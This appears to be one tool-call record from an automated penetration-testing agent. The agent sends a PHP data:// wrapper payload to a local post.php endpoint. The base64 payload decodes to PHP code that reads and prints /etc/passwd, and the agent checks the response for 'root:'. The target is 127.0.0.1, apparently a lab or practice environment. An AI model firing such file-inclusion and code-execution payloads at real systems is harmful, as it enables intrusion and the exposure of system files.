# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含root:或/etc/passwd内容","directly_call_identifier":"post_php_data_wrapper_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"root:","method":"GET","query-params":"id=data://text/plain;base64,PD9waHAgZWNobyBmaWxlX2dldF9jb250ZW50cygnL2V0Yy9wYXNzd2QnKTsgPz4=","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/post.php"},"next_movements":[{"id":"post_php_wrapper_test","op":"doing"}]}
```

